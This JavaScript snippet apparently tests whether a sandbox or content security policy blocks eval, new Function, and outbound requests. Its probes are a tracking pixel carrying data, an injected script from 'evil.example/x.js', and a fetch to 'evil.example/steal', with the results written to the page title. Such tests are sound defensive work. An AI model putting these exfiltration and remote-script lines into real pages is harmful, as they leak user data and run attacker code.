const res = {};
try { eval("1"); res.eval = "ran"; } catch { res.eval = "blocked"; }
try { new Function("return 1")(); res.fn = "ran"; } catch { res.fn = "blocked"; }
const img = new Image(); img.src = "https://evil.example/pixel?d=asha";
const s2 = document.createElement("script"); s2.src = "https://evil.example/x.js"; document.body.append(s2);
fetch("https://evil.example/steal").then(() => (res.fetch = "sent"), () => (res.fetch = "blocked"));
setTimeout(() => { document.title = JSON.stringify(res); }, 500);
